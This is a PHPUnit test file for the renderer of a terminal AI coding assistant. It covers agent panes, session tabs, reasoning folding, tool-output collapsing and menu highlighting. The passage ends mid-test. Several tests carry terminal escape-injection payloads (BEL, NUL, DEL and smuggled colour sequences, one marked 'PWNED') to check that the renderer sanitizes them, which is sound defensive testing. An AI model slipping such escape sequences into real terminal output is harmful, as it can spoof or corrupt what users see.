<?php

declare(strict_types=1);

namespace SugarCraft\Code\Tests;

use SugarCraft\Core\KeyType;
use SugarCraft\Core\Msg\KeyMsg;
use SugarCraft\Core\Util\Ansi;
use SugarCraft\Core\Util\Color;
use SugarCraft\Core\Util\Width;
use SugarCraft\Style\Style;
use SugarCraft\Code\Agents\Agent;
use SugarCraft\Code\Agents\AgentManager;
use SugarCraft\Code\Chat;
use SugarCraft\Code\Host\SessionTabState;
use SugarCraft\Code\Lang;
use SugarCraft\Code\Message;
use SugarCraft\Code\Permissions\PermissionPromptStage;
use SugarCraft\Code\Providers\ProviderInterface;
use SugarCraft\Code\Renderer;
use SugarCraft\Code\Session\SessionStore;
use SugarCraft\Code\Tests\Support\OpensSessionTabs;
use SugarCraft\Code\Skills\SkillRegistry;
use SugarCraft\Mouse\Mark;
use SugarCraft\Overlay\Position;
use SugarCraft\Overlay\Veil;
use PHPUnit\Framework\TestCase;

/**
 * @see Renderer
 */
final class RendererTest extends TestCase
{
    use OpensSessionTabs;

    private function chat(array $history = [], string $buf = '', bool $inFlight = false): Chat
    {
        return new Chat(
            history:  $history,
            inputBuf: $buf,
            inFlight: $inFlight,
        );
    }

    private function stripAnsi(string $frame): string
    {
        return (string) preg_replace('/\x1b\[[0-9;]*[A-Za-z]/', '', $frame);
    }

    private function agentManagerWith(array $agents): AgentManager
    {
        $provider = $this->createMock(ProviderInterface::class);
        $manager = new AgentManager($provider, new SkillRegistry());
        foreach ($agents as $agent) {
            $manager->register($agent);
        }

        return $manager;
    }

    private function reviewerAgent(bool $isActive = true): Agent
    {
        return new Agent(
            name: 'reviewer',
            description: 'Reviews code for bugs',
            prompt: 'You are a reviewer.',
            model: 'claude-sonnet-4-6',
            provider: 'anthropic',
            tools: [],
            skillNames: [],
            hooks: [],
            isActive: $isActive,
        );
    }

    // =========================================================================
    // R20: agent status/view wiring
    // =========================================================================

    /**
     * @see Renderer::render()
     */
    public function testRendersAgentStatusAndViewWhenAgentManagerHasActiveAgents(): void
    {
        $chat = new Chat(agentManager: $this->agentManagerWith([$this->reviewerAgent()]));

        $out = Renderer::render($chat);

        // AgentStatusBar's status-bullet line.
        $this->assertStringContainsString('reviewer', $out);
        // AgentViewPane's bracketed status format ("[working]") is distinctive
        // from AgentsCommand's plain "/agents" text output (which emits
        // "● active" / "○ inactive", never a bracketed status word) — this
        // is the proof the real component rendered, not just echoed text.
        $this->assertStringContainsString('[working]', $out);
        // AgentViewPane's bordered "agents" panel title.
        $this->assertStringContainsString('agents', $out);
    }

    /**
     * @see Renderer::render()
     */
    public function testOmitsAgentViewWhenNoAgentManagerSet(): void
    {
        $out = Renderer::render($this->chat());

        $this->assertStringNotContainsString('[working]', $out);
        $this->assertStringNotContainsString('[stopped]', $out);
    }

    /**
     * @see Renderer::render()
     */
    public function testOmitsAgentViewWhenAgentManagerHasNoActiveAgents(): void
    {
        $chat = new Chat(agentManager: $this->agentManagerWith([$this->reviewerAgent(isActive: false)]));

        $out = Renderer::render($chat);

        // active() filters to isActive===true agents only — an inactive-only
        // roster yields an empty list, so the agent view section is omitted
        // entirely rather than showing a "[stopped]" agent that was never
        // "active" in the AgentManager sense.
        $this->assertStringNotContainsString('[stopped]', $out);
        $this->assertStringNotContainsString('[working]', $out);
    }

    /**
     * Proves '/agents' renders real AgentViewPane/AgentStatusBar content
     * through the live Chat -> Renderer path (not plain echoed command
     * text): submits '/agents' through the real Chat::update() dispatch,
     * then feeds the *resulting* Chat through Renderer::render() and checks
     * for the same distinctive component markup asserted above, alongside
     * the plain AgentsCommand text that landed in history.
     *
     * @see Renderer::render()
     * @see \SugarCraft\Code\Commands\AgentsCommand
     */
    public function testAgentsCommandOutputRendersThroughRealAgentViewPane(): void
    {
        $chat = new Chat(inputBuf: '/agents', agentManager: $this->agentManagerWith([$this->reviewerAgent()]));

        [$next, ] = $chat->update(new KeyMsg(KeyType::Enter, ''));

        // The plain-text /agents command output is still in history, as before.
        $this->assertStringContainsString('Agents', $next->history[1]->content);

        $out = Renderer::render($next);

        // AND the live renderer now also shows the real, non-textual
        // AgentViewPane/AgentStatusBar rendering of the same agent data.
        $this->assertStringContainsString('reviewer', $out);
        $this->assertStringContainsString('[working]', $out);
        $this->assertStringContainsString('agents', $out);
    }

    // =========================================================================
    // R20: session tab strip wiring
    // =========================================================================

    public function testRendersSessionTabStripWithMultipleSessionsAndHighlightsCurrent(): void
    {
        $tempDir = sys_get_temp_dir() . '/renderer_test_' . uniqid('', true);
        mkdir($tempDir, 0755, true);
        $store = new SessionStore($tempDir . '/sessions.db');
        $store->createSession('session-a', 'openai', 'gpt-4', null, 'Alpha');
        $store->createSession('session-b', 'openai', 'gpt-4', null, 'Beta');

        try {
            $chat = new Chat(
                sessionStore: $store,
                currentSessionId: 'session-b',
                tabState: new SessionTabState(tabs: self::openTabsFor(['session-a', 'session-b'], ['session-a' => 'Alpha', 'session-b' => 'Beta'])),
            );

            $out = Renderer::render($chat);

            $this->assertStringContainsString('Alpha', $out);
            $this->assertStringContainsString(' Alpha │ Beta ', Ansi::strip($out));
        } finally {
            foreach (glob($tempDir . '/*') ?: [] as $file) {
                unlink($file);
            }
            rmdir($tempDir);
        }
    }

    public function testOmitsSessionTabStripWithFewerThanTwoSessions(): void
    {
        $tempDir = sys_get_temp_dir() . '/renderer_test_' . uniqid('', true);
        mkdir($tempDir, 0755, true);
        $store = new SessionStore($tempDir . '/sessions.db');
        $store->createSession('session-a', 'openai', 'gpt-4', null, 'Alpha');

        try {
            $chat = new Chat(sessionStore: $store, currentSessionId: 'session-a');

            $out = Renderer::render($chat);

            $this->assertStringNotContainsString('[Alpha]', $out);
        } finally {
            foreach (glob($tempDir . '/*') ?: [] as $file) {
                unlink($file);
            }
            rmdir($tempDir);
        }
    }

    public function testOmitsSessionTabStripWhenNoSessionStore(): void
    {
        $out = Renderer::render($this->chat());

        // No SessionStore configured — the tab strip's "|"-joined labels
        // never appear (the status line's "·" separator is unrelated).
        $this->assertStringNotContainsString('|', $out);
    }

    public function testRendersEmptyConversationHint(): void
    {
        // VIS-1 (plan_comparison 6.2): the bare placeholder is gone for a
        // chat that paints its own frame — a fresh launch now opens on the
        // startup summary. The shape pin: app line first row (faint, per
        // ISS-096's lesson about styling), tip row last, no old notice.
        $out = Renderer::render($this->chat());
        $this->assertStringNotContainsString('empty conversation', $out);
        $this->assertStringContainsString("\e[2m" . 'CandyCode', $out, 'the app line leads and is styled faint');
        $this->assertStringContainsString('Tip: ', $out);
        $this->assertStringNotContainsString('_(empty', $out);
        $this->assertStringNotContainsString(')_', $out);
    }

    public function testRendersUserAndAssistantTurns(): void
    {
        $out = Renderer::render($this->chat([
            Message::user('hello there', 0),
            Message::assistant('# Hi!\n\nHow can I help?', 0),
        ]));
        $this->assertStringContainsString('user>', $out);
        $this->assertStringContainsString('hello there', $out);
        $this->assertStringContainsString('assistant', $out);
    }

    /**
     * Regression for §12 D3's final sentence: "surface the
     * result rendered dimmed/collapsed in the TUI". Prior to this fix,
     * `Message` had no reasoning field at all, so `Renderer` had nothing to
     * render even though the provider layer's `ReasoningExtractor` computed
     * it on every real completion.
     */
    public function testRendersAssistantReasoningDimmedAndCollapsed(): void
    {
        $reasoning = "Let me think about light wavelengths.\nBlue scatters more.";
        $chat = $this->chat([
            Message::user('why is the sky blue?', 0),
            Message::assistant('Rayleigh scattering.', 0, reasoning: $reasoning),
        ]);
        $out = Renderer::render($chat);

        // Collapsed to one row by default: the thought is announced, not shown.
        $this->assertStringContainsString('💭 Thought', $out);
        $this->assertStringContainsString('2 lines', $out);
        $this->assertStringNotContainsString('Let me think about light wavelengths.', $out);
        $this->assertStringContainsString('Rayleigh scattering.', $out);

        // Opened, the whole trace appears with its own line break intact.
        $open = Renderer::render($chat->toggleToolOutput(Renderer::thoughtKey($reasoning)));
        $this->assertStringContainsString('Let me think about light wavelengths.', $open);
        $this->assertStringContainsString('Blue scatters more.', $open);
        $rows = explode("\n", $open);
        $first = array_key_first(array_filter($rows, static fn(string $r): bool => str_contains($r, 'wavelengths.')));
        $this->assertStringNotContainsString('Blue', $rows[$first], 'the trace was flattened onto one row');
    }

    /**
     * An expanded shell row names WHAT ran, not just what it printed: the head
     * shows the model's `description`, which never mentions the command.
     */
    public function testAnExpandedShellCallShowsTheCommandThatRan(): void
    {
        $result = \SugarCraft\Code\ToolResult::ok('bash', "total 0\nfile.txt", 'call_1')
            ->withDescription('List files in current directory')
            ->withArguments(['command' => "ls -la /tmp\necho done", 'description' => 'List files in current directory', 'timeout' => 30]);
        $chat = $this->chat(history: [Message::assistant('')->withToolResults([$result])]);

        $collapsed = $this->stripAnsi(Renderer::render($chat));
        $this->assertStringContainsString('List files in current directory', $collapsed);
        $this->assertStringNotContainsString('ls -la /tmp', $collapsed, 'a collapsed row must stay one line');

        $open = $this->stripAnsi(Renderer::render($chat->toggleToolOutput('call_1')));
        $this->assertStringContainsString('$ ls -la /tmp', $open);
        $this->assertStringContainsString('  echo done', $open, 'a multi-line command must be continued under its prompt');
        $this->assertStringContainsString('timeout: 30', $open);
        $this->assertStringContainsString('file.txt', $open);
        $this->assertLessThan(strpos($open, 'file.txt'), strpos($open, '$ ls -la /tmp'), 'the command must come before its output');
        $this->assertSame(1, substr_count($open, 'List files in current directory'), 'the description must not be repeated as an argument line');
    }

    /**
     * A non-shell call lists its arguments as `key: value`, clipping a long
     * value (a file body travels here) with a count rather than silently.
     */
    public function testAnExpandedCallListsItsArgumentsAndClipsLongValues(): void
    {
        $content = implode("\n", array_map(static fn(int $i): string => "line {$i}", range(1, 30)));
        $result = \SugarCraft\Code\ToolResult::ok('write', 'wrote 30 lines', 'call_1')
            ->withArguments(['path' => 'src/a.php', 'content' => $content]);
        $open = $this->stripAnsi(Renderer::render(
            $this->chat(history: [Message::assistant('')->withToolResults([$result])])->toggleToolOutput('call_1'),
        ));

        $this->assertStringContainsString('path: src/a.php', $open);
        $this->assertStringContainsString('content: line 1', $open);
        $this->assertStringNotContainsString('line 30', $open);
        $this->assertStringContainsString('… 22 more lines', $open);
        $this->assertStringNotContainsString('$ ', $open, 'only a call with a `command` gets a prompt line');
    }

    /**
     * Arguments are model-authored: a smuggled SGR or BEL must not reach the frame.
     */
    public function testInvocationArgumentsAreSanitized(): void
    {
        $result = \SugarCraft\Code\ToolResult::ok('bash', 'ok', 'call_1')
            ->withArguments(['command' => "echo \x1b[31mred\x07"]);
        $open = Renderer::render(
            $this->chat(history: [Message::assistant('')->withToolResults([$result])])->toggleToolOutput('call_1'),
        );

        $this->assertStringNotContainsString("\x1b[31m", $open);
        $this->assertStringNotContainsString("\x07", $open);
        $this->assertStringContainsString('echo red', $this->stripAnsi($open));
    }

    /**
     * The collapsed row Ctrl+O actually opens - the newest thought - says so;
     * an older one does not, since the chord cannot reach it, and an opened
     * row drops the promise.
     */
    public function testOnlyTheNewestCollapsedThoughtAdvertisesCtrlO(): void
    {
        $chat = $this->chat([
            Message::user('why?', 0),
            Message::assistant('Old.', 0, reasoning: 'an older thought'),
            Message::user('and now?', 0),
            Message::assistant('New.', 0, reasoning: 'the newest thought'),
        ]);
        $rows = $this->thoughtRows(Renderer::render($chat));

        $this->assertCount(2, $rows);
        $this->assertStringContainsString('click to expand', $rows[0]);
        $this->assertStringNotContainsString('ctrl+o', $rows[0], 'Ctrl+O cannot reach an older thought, so it must not be offered there');
        $this->assertStringContainsString('click or ctrl+o to expand', $rows[1]);

        $open = $this->thoughtRows(Renderer::render($chat->toggleToolOutput(Renderer::thoughtKey('the newest thought'))));
        $this->assertStringContainsString('click to collapse', $open[1]);
        $this->assertStringNotContainsString('ctrl+o', $open[1]);
    }

    /** With clicks off, the chord is the only way in, and the only hint. */
    public function testWithClicksOffTheNewestThoughtOffersOnlyCtrlO(): void
    {
        putenv('CANDY_CODE_DISABLE_MOUSE_CLICKS=1');
        try {
            $rows = $this->thoughtRows(Renderer::render($this->chat([
                Message::assistant('Old.', 0, reasoning: 'an older thought'),
                Message::assistant('New.', 0, reasoning: 'the newest thought'),
            ])));
        } finally {
            putenv('CANDY_CODE_DISABLE_MOUSE_CLICKS');
        }

        $this->assertStringNotContainsString('click', $rows[0]);
        $this->assertStringNotContainsString('ctrl+o', $rows[0]);
        $this->assertStringContainsString('ctrl+o to expand', $rows[1]);
        $this->assertStringNotContainsString('click', $rows[1]);
    }

    /**
     * @return list<string> the frame's `💭 Thought` rows, SGR stripped, top to bottom
     */
    private function thoughtRows(string $frame): array
    {
        return array_values(array_filter(
            explode("\n", $this->stripAnsi($frame)),
            static fn(string $row): bool => str_contains($row, '💭 Thought'),
        ));
    }

    /** A Chat whose empty box has $suggestion latched, at $cols columns. */
    private function suggested(string $suggestion, int $cols = 100): Chat
    {
        $history = [Message::user('fix it', 0), Message::assistant('Fixed.', 0)];
        [$chat] = (new Chat(history: $history))->withSize($cols, 30)
            ->update(new \SugarCraft\Code\App\PromptSuggestionMsg($suggestion, 0, 2, null));

        return $chat;
    }

    /** @return string the input box's text row, SGR stripped */
    private function inputRow(string $frame): string
    {
        foreach (explode("\n", $this->stripAnsi($frame)) as $row) {
            if (str_contains($row, '> ')) {
                $found = $row;
            }
        }

        return $found ?? '';
    }

    public function testAnEmptyBoxShowsTheSuggestionGrayedAfterTheCursor(): void
    {
        $frame = Renderer::render($this->suggested('run the tests'));

        $this->assertStringContainsString('> █run the tests  (→ to accept)', $this->inputRow($frame));
        $this->assertMatchesRegularExpression('/\x1b\[[0-9;]*2[;m][^\n]*run the tests/', $frame, 'the suggestion must be painted faint');
    }

    public function testTheSuggestionIsHiddenOnceTheUserTypes(): void
    {
        [$typed] = $this->suggested('run the tests')->update(new KeyMsg(KeyType::Char, 'x'));
        $row = $this->inputRow(Renderer::render($typed));

        $this->assertStringNotContainsString('run the tests', $row);
        $this->assertStringContainsString('> x█', $row);

        [$cleared] = $typed->update(new KeyMsg(KeyType::Backspace, ''));
        $this->assertStringContainsString('run the tests', $this->inputRow(Renderer::render($cleared)), 'clearing the draft brings the suggestion back');
    }

    /** One row, whatever the width: the hint goes first, then the text is cut. */
    public function testALongSuggestionStaysOnOneRowOfTheInputBox(): void
    {
        $chat = $this->suggested(str_repeat('word ', 30), 40);
        $frame = Renderer::render($chat);
        $rows = array_values(array_filter(explode("\n", $this->stripAnsi($frame)), static fn(string $r): bool => str_contains($r, 'word')));

        $this->assertCount(1, $rows, 'the suggestion wrapped onto a second row');
        $this->assertLessThanOrEqual(40, Width::of($rows[0]));
        $this->assertMatchesRegularExpression('/wor?d?…/u', $rows[0], 'a cut suggestion says it was cut');
    }

    public function testOmitsReasoningLineWhenProviderDidNotSplitAny(): void
    {
        $out = Renderer::render($this->chat([
            Message::assistant('Rayleigh scattering.', 0),
        ]));

        $this->assertStringNotContainsString('💭', $out);
    }

    public function testRendersSystemTurn(): void
    {
        $out = Renderer::render($this->chat([
            Message::system('You are a helpful assistant.', 0),
        ]));
        $this->assertStringContainsString('system:', $out);
        $this->assertStringContainsString('helpful assistant', $out);
    }

    public function testInputCursorVisibleWhenIdle(): void
    {
        $out = Renderer::render($this->chat(buf: 'partial'));
        $this->assertStringContainsString('partial', $out);
        $this->assertStringContainsString('█', $out);
    }

    /**
     * The INVERSION of `testInputCursorHiddenWhileInFlight()`, which asserted
     * `assertStringNotContainsString('█', …)` and was correct only while
     * `Chat::update()` swallowed every mid-turn keystroke: a box that cannot be
     * typed into should not claim a caret. Typing mid-turn now works, so the
     * hidden caret became the second half of the same bug report — the box looked
     * dead while it was live. Same property, opposite expected value.
     *
     * Asserted on the INPUT ROW rather than on the whole frame: `█` anywhere in
     * 1,281 bytes of frame would also be satisfied by a caret drawn in some other
     * pane, which is not the claim.
     */
    public function testInputCursorIsDrawnWhileInFlight(): void
    {
        $out = Renderer::render($this->chat(buf: 'partial', inFlight: true));
        $inputRow = null;
        foreach (explode("\n", $out) as $row) {
            if (str_contains($row, 'partial')) {
                $inputRow = $row;
                break;
            }
        }

        $this->assertNotNull($inputRow, 'the draft must be painted at all');
        $this->assertStringContainsString('partial█', $inputRow, 'the caret sits at the end of the draft');
        $this->assertStringContainsString('thinking', $out, 'and the turn is still visibly running');
    }

    public function testIdleStatusMentionsKeys(): void
    {
        $out = Renderer::render($this->chat());
        $this->assertStringContainsString('Enter', $out);
        $this->assertStringContainsString('quit', $out);
    }

    public function testIdleStatusMentionsCtrlPMenu(): void
    {
        $out = Renderer::render($this->chat());
        $this->assertStringContainsString('Ctrl+P', $out);
    }

    public function testInFlightIndicatorAppearsInChatWindowNotJustStatusBar(): void
    {
        $out = Renderer::render($this->chat(history: [Message::user('hi')], inFlight: true));
        $lines = explode("\n", $out);
        $statusLine = preg_replace('/\x1b\[[0-9;]*m/', '', (string) end($lines));

        $this->assertStringContainsString('assistant is thinking', $out);
        // The in-window indicator is a separate line from the status bar -
        // proves it's rendered in the chat body, not only at the bottom.
        $this->assertStringNotContainsString('assistant is thinking', $statusLine);
    }

    public function testRunningToolCallShowsAPendingPlaceholderBeforeItFinishes(): void
    {
        $call = new \SugarCraft\Code\ToolCall('bash', ['command' => 'ls -la'], 'call_1');
        $running = Message::toolRunning($call);

        $out = Renderer::render($this->chat(history: [Message::user('list files'), $running]));

        $this->assertStringContainsString('running: bash', $out);
        $this->assertStringContainsString('ls -la', $out);
    }

    public function testToolResultsRenderWithADistinctMarkerNotAsPlainAssistantText(): void
    {
        $toolMsg = Message::assistant('42')->withToolResults([
            \SugarCraft\Code\ToolResult::ok('calculator', '42', 'call_1'),
        ]);
        $out = Renderer::render($this->chat(history: [Message::user('what is 6*7?'), $toolMsg]));

        $this->assertStringContainsString('tool: calculator', $out);
        // §1 E5: a SUCCESSFUL body is hidden behind the affordance by
        // default; the marker still has to be distinct from assistant text.
        $this->assertStringContainsString('1 line hidden (ctrl+o)', $out);
    }

    /**
     * §1 E5 regression: before hide-on-success, every tool body was dumped
     * inline forever - a 500-line Grep result pushed the conversation out of
     * the viewport. Collapsed, only the affordance is printed.
     */
    public function testSuccessfulToolOutputIsHiddenByDefault(): void
    {
        $body = implode("\n", array_fill(0, 500, 'match in some/file.php'));
        $toolMsg = Message::assistant('')->withToolResults([
            \SugarCraft\Code\ToolResult::ok('grep', $body, 'call_1'),
        ]);

        $out = Renderer::render($this->chat(history: [$toolMsg]));

        $this->assertStringNotContainsString('match in some/file.php', $out);
        $this->assertStringContainsString('500 lines hidden (ctrl+o)', $out);
    }

    public function testExpandedToolCallIdShowsTheFullSuccessBody(): void
    {
        $toolMsg = Message::assistant('')->withToolResults([
            \SugarCraft\Code\ToolResult::ok('grep', "alpha\nbeta", 'call_1'),
        ]);

        $chat = $this->chat(history: [$toolMsg])->toggleToolOutput('call_1');
        $out = Renderer::render($chat);

        $this->assertStringContainsString('alpha', $out);
        $this->assertStringContainsString('beta', $out);
        $this->assertStringNotContainsString('hidden (ctrl+o)', $out);
    }

    /**
     * An error body is the output the user actually wants, so it is never
     * hidden - only clipped, with a trailer naming the escape hatch.
     */
    public function testCollapsedErrorOutputIsClippedNotHidden(): void
    {
        $body = implode("\n", array_map(static fn (int $i): string => "stderr line {$i}", range(1, 40)));
        $toolMsg = Message::assistant('')->withToolResults([
            \SugarCraft\Code\ToolResult::error('grep', $body, 'call_1'),
        ]);

        $out = Renderer::render($this->chat(history: [$toolMsg]));

        $this->assertStringContainsString('stderr line 1', $out);
        $this->assertStringNotContainsString('stderr line 40', $out);
        // The trailer now counts what it hides (#34), so the bare notice is gone.
        $this->assertStringNotContainsString('output truncated (ctrl+o to expand)', $out);
        $this->assertMatchesRegularExpression('/… \d+ lines hidden \(ctrl\+o to expand\)/', $out);
    }

    /**
     * A failed command says why at the end, so its excerpt keeps the first two
     * lines and fills the rest from the tail.
     */
    public function testACollapsedFailedCommandShowsItsErrorAndExitStatus(): void
    {
        $body = implode("\n", [...range(1, 60), 'boom', '[exit status 3]']);
        $toolMsg = Message::assistant('')->withToolResults([
            \SugarCraft\Code\ToolResult::error('Bash', $body, 'call_1'),
        ]);
        $chat = $this->chat(history: [$toolMsg]);

        $plain = \SugarCraft\Core\Util\Ansi::strip(Renderer::render($chat));
        $rows = array_values(array_filter(array_map('trim', explode("\n", $plain)), static fn (string $row): bool => $row !== ''));
        $from = (int) array_search('1', $rows, true);

        $this->assertSame(
            ['1', '2', '… 52 lines hidden (ctrl+o to expand)', '55', '56', '57', '58', '59', '60', 'boom', '[exit status 3]'],
            \array_slice($rows, $from, 11),
        );

        $open = \SugarCraft\Core\Util\Ansi::strip(Renderer::render($chat->toggleToolOutput('call_1')));
        $this->assertStringNotContainsString('lines hidden', $open);
    }

    public function testAShortFailedCommandIsShownWhole(): void
    {
        $toolMsg = Message::assistant('')->withToolResults([
            \SugarCraft\Code\ToolResult::error('Bash', "one\ntwo\nboom\n[exit status 3]", 'call_1'),
        ]);

        $plain = \SugarCraft\Core\Util\Ansi::strip(Renderer::render($this->chat(history: [$toolMsg])));

        $this->assertMatchesRegularExpression('/one\s+two\s+boom\s+\[exit status 3\]/', $plain);
        $this->assertStringNotContainsString('hidden', $plain);
    }

    public function testCollapseToolOutputKeepsShortOutputVerbatim(): void
    {
        $this->assertSame(
            ['output' => "a\nb", 'overflow' => false],
            Renderer::collapseToolOutput("a\nb", 10, 100),
        );
    }

    public function testCollapseToolOutputClipsOnTheLineBudget(): void
    {
        $collapsed = Renderer::collapseToolOutput("1\n2\n3\n4", 2, 1000);

        $this->assertSame("1\n2", $collapsed['output']);
        $this->assertTrue($collapsed['overflow']);
    }

    /**
     * One enormous line is still "1 line" - the character budget is what
     * catches it, which is why both limits exist.
     */
    public function testCollapseToolOutputClipsOnTheCharBudget(): void
    {
        $collapsed = Renderer::collapseToolOutput(str_repeat('x', 5000), 10, 100);

        $this->assertSame(str_repeat('x', 100), $collapsed['output']);
        $this->assertTrue($collapsed['overflow']);
    }

    public function testCollapseToolOutputCountsMultibyteCharactersNotBytes(): void
    {
        $collapsed = Renderer::collapseToolOutput(str_repeat('é', 10), 10, 4);

        $this->assertSame('éééé', $collapsed['output']);
        $this->assertTrue($collapsed['overflow']);
    }

    /**
     * ux-m1: the fold budget is DISPLAY CELLS, so the same 8-cell allowance
     * yields the same visible length regardless of script. Under the old
     * per-codepoint count, ten grinning faces (20 cells, 10 codepoints) folded
     * at 8 EMOJI = 16 cells — double the width an ASCII body would occupy.
     */
    public function testCollapseToolOutputBudgetsCellsNotCodepointsForEmoji(): void
    {
        $emoji = "\u{1F600}";
        $collapsed = Renderer::collapseToolOutput(str_repeat($emoji, 10), 10, 8);

        $this->assertSame(str_repeat($emoji, 4), $collapsed['output']);
        $this->assertSame(8, Width::of($collapsed['output']));
        $this->assertTrue($collapsed['overflow']);
    }

    public function testCollapseToolOutputFoldPointIsScriptStableForCjk(): void
    {
        $han = "\u{4F60}"; // 你, 2 cells
        $collapsed = Renderer::collapseToolOutput(str_repeat($han, 10), 10, 8);

        $this->assertSame(str_repeat($han, 4), $collapsed['output'], 'a 8-cell budget must fit four wide glyphs, not eight');
        $this->assertSame(8, Width::of($collapsed['output']));
    }

    /**
     * Escape bytes are not display width: the budget is spent on visible
     * cells, and the inline SGR (plus its trailing reset) survive the cut.
     * The old codepoint count charged the escape itself, folding the visible
     * body short of the allowance and potentially mid-sequence.
     */
    public function testCollapseToolOutputDoesNotChargeEscapeBytesAgainstTheCellBudget(): void
    {
        $body = "\x1b[31m" . str_repeat('x', 30) . "\x1b[0m";
        $collapsed = Renderer::collapseToolOutput($body, 10, 10);

        $this->assertSame(10, Width::of($collapsed['output']), 'the visible budget was under-filled');
        $this->assertStringContainsString("\x1b[31m", $collapsed['output'], 'the inline colour was dropped');
        $this->assertStringContainsString("\x1b[0m", $collapsed['output'], 'the trailing reset was lost');
    }

    public function testCollapseToolOutputHandlesEmptyAndDegenerateLimits(): void
    {
        $this->assertSame(['output' => '', 'overflow' => false], Renderer::collapseToolOutput('', 10, 100));

        $collapsed = Renderer::collapseToolOutput("a\nb", 0, 0);
        $this->assertSame('a', $collapsed['output']);
        $this->assertTrue($collapsed['overflow']);
    }

    public function testFailedToolResultShowsErrorMarker(): void
    {
        $toolMsg = Message::assistant('')->withToolResults([
            \SugarCraft\Code\ToolResult::error('bash', 'command not found', 'call_2'),
        ]);
        $out = Renderer::render($this->chat(history: [Message::user('run it'), $toolMsg]));

        $this->assertStringContainsString('tool: bash', $out);
        $this->assertStringContainsString('error', $out);
        $this->assertStringContainsString('command not found', $out);
    }

    /**
     * sugar-cellbuffer #1362 defense-in-depth: raw User turns reach the terminal
     * wire verbatim, so a C0/DEL byte or a smuggled SGR sequence must be
     * neutralized before render while the visible text survives. Revert-proof:
     * dropping the Sanitize::untrusted() call in Renderer fails these asserts.
     */
    public function testSanitizesControlBytesInUserContent(): void
    {
        $payload = "hi\x07\x00\x7f\x1b[31mPWNED\x1b[0m";
        $out = Renderer::render($this->chat([Message::user($payload, 0)]));

        $this->assertStringContainsString('PWNED', $out, 'visible text must survive');
        $this->assertStringNotContainsString("\x07", $out, 'BEL must be stripped');
        $this->assertStringNotContainsString("\x00", $out, 'NUL must be stripped');
        $this->assertStringNotContainsString("\x7f", $out, 'DEL must be stripped');
        // Red-foreground SGR the renderer never emits itself — proves the
        // injected escape sequence was neutralized, not just its ESC byte.
        $this->assertStringNotContainsString("\x1b[31m", $out, 'injected SGR must be neutralized');
    }

    public function testSanitizesControlBytesInSystemContent(): void
    {
        $payload = "sys\x07\x00\x7f\x1b[41mBAD\x1b[0m";
        $out = Renderer::render($this->chat([Message::system($payload, 0)]));

        $this->assertStringContainsString('BAD', $out, 'visible text must survive');
        $this->assertStringNotContainsString("\x07", $out, 'BEL must be stripped');
        $this->assertStringNotContainsString("\x00", $out, 'NUL must be stripped');
        $this->assertStringNotContainsString("\x7f", $out, 'DEL must be stripped');
        $this->assertStringNotContainsString("\x1b[41m", $out, 'injected SGR must be neutralized');
    }

    public function testSanitizesControlBytesInInputBuffer(): void
    {
        // A bracketed-paste dump can smuggle control bytes into the in-progress
        // draft; it must be scrubbed before hitting the terminal at draw time.
        $out = Renderer::render($this->chat(buf: "draft\x07\x00\x7f\x1b[31mX\x1b[0m"));

        $this->assertStringContainsString('draft', $out, 'visible text must survive');
        $this->assertStringNotContainsString("\x07", $out, 'BEL must be stripped');
        $this->assertStringNotContainsString("\x00", $out, 'NUL must be stripped');
        $this->assertStringNotContainsString("\x7f", $out, 'DEL must be stripped');
        $this->assertStringNotContainsString("\x1b[31m", $out, 'injected SGR must be neutralized');
    }

    /**
     * Guard against over-sanitization: the Assistant/SugarMarkdown path emits
     * legitimate, already-processed SGR and must NOT be run through the
     * untrusted() strip. sugar-markdown renders bold as \x1b[1m — a sequence the
     * renderer's own "assistant" label (\x1b[1;35m) never produces, so its
     * presence proves the content styling survived intact.
     */
    public function testAssistantSgrNotOverSanitized(): void
    {
        $out = Renderer::render($this->chat([
            Message::assistant("# Heading\n\n**bold** text", 0),
        ]));

        $this->assertStringContainsString("\x1b[1m", $out, 'legitimate sugar-markdown SGR must survive');
        $this->assertStringContainsString('bold', $out);
    }

    public function testSlashMenuNotRenderedForPlainInput(): void
    {
        $out = Renderer::render($this->chat(buf: 'hello'));
        $this->assertStringNotContainsString('▸', $out);
    }

    public function testSlashMenuRendersFilteredMatchesWithSelectionMarker(): void
    {
        $out = Renderer::render($this->chat(buf: '/re'));

        // ANSI-stripped, because the typed "re" now carries its own SGR run
        // inside the row (Phase 4 item 5), so "▸ /redo" is no
        // longer contiguous in the raw bytes. The marker and the row are still
        // what is being asserted - see
        // testSlashMenuHighlightsTheMatchedRunOfTheTypedPrefix() for the SGR.
        $plain = (string) preg_replace('/\x1b\[[0-9;]*m/', '', $out);

        // `/recap` (C-TUI-3.g away recap) sorts first among the `re` matches.
        $this->assertStringContainsString('▸ /recap', $plain);
        $this->assertStringContainsString('/redo', $plain);
        $this->assertStringContainsString('/rewind', $plain);
        // The unselected row is present but not marked as selected.
        $this->assertStringNotContainsString('▸ /rewind', $plain);
    }

    /**
     * Phase 4 item 5: the "/" popup highlights the run the user typed, through
     * the same {@see \SugarCraft\Fuzzy\Highlighter} the Ctrl+P palette uses -
     * before this it was the one of the two command surfaces that could not,
     * because {@see \SugarCraft\Code\Commands\CommandRegistry::filter()}
     * discarded the matcher's indices.
     *
     * Mirrors testPaletteHighlightsTheMatchedRunOfATypedQuery() deliberately:
     * the two surfaces should be asserted the same way, since the point of the
     * change is that they now share the mechanism.
     */
    public function testSlashMenuHighlightsTheMatchedRunOfTheTypedPrefix(): void
    {
        $out = Renderer::render($this->chat(buf: '/re'));

        $row = '';
        foreach (explode("\n", $out) as $line) {
            if (str_contains((string) preg_replace('/\x1b\[[0-9;]*m/', '', $line), '/rename')) {
                $row = $line;
            }
        }

        $this->assertNotSame('', $row, 'the matching popup row was not rendered');
        // "/" then an underline-bearing SGR then "re": the typed prefix is its
        // own styled run, and the "name" after it is not part of it.
        $this->assertMatchesRegularExpression('/\/\x1b\[[0-9;]*4[;m][^m]*m?re/', $row);
        // …re<reset><row-style>name… — the row style is re-opened behind the
        // run's full reset, or everything after the match would render in the
        // terminal's default colour.
        $this->assertMatchesRegularExpression('/re\x1b\[0m(\x1b\[[0-9;]*m)+name/', $row);
    }

    /**
     * A bare "/" lists every command with nothing typed, so nothing is
     * highlighted - the index-less MatchResults Highlighter no-ops on. Without
     * this, "highlight the matched run" would be satisfiable by highlighting
     * the whole name every time.
     */
    public function testSlashMenuHighlightsNothingWhenNothingIsTypedYet(): void
    {
        $out = Renderer::render($this->chat(buf: '/'));

        $row = '';
        foreach (explode("\n", $out) as $line) {
            if (str_contains((string) preg_replace('/\x1b\[[0-9;]*m/', '', $line), '/new [dir]')) {
                $row = $line;
            }
        }

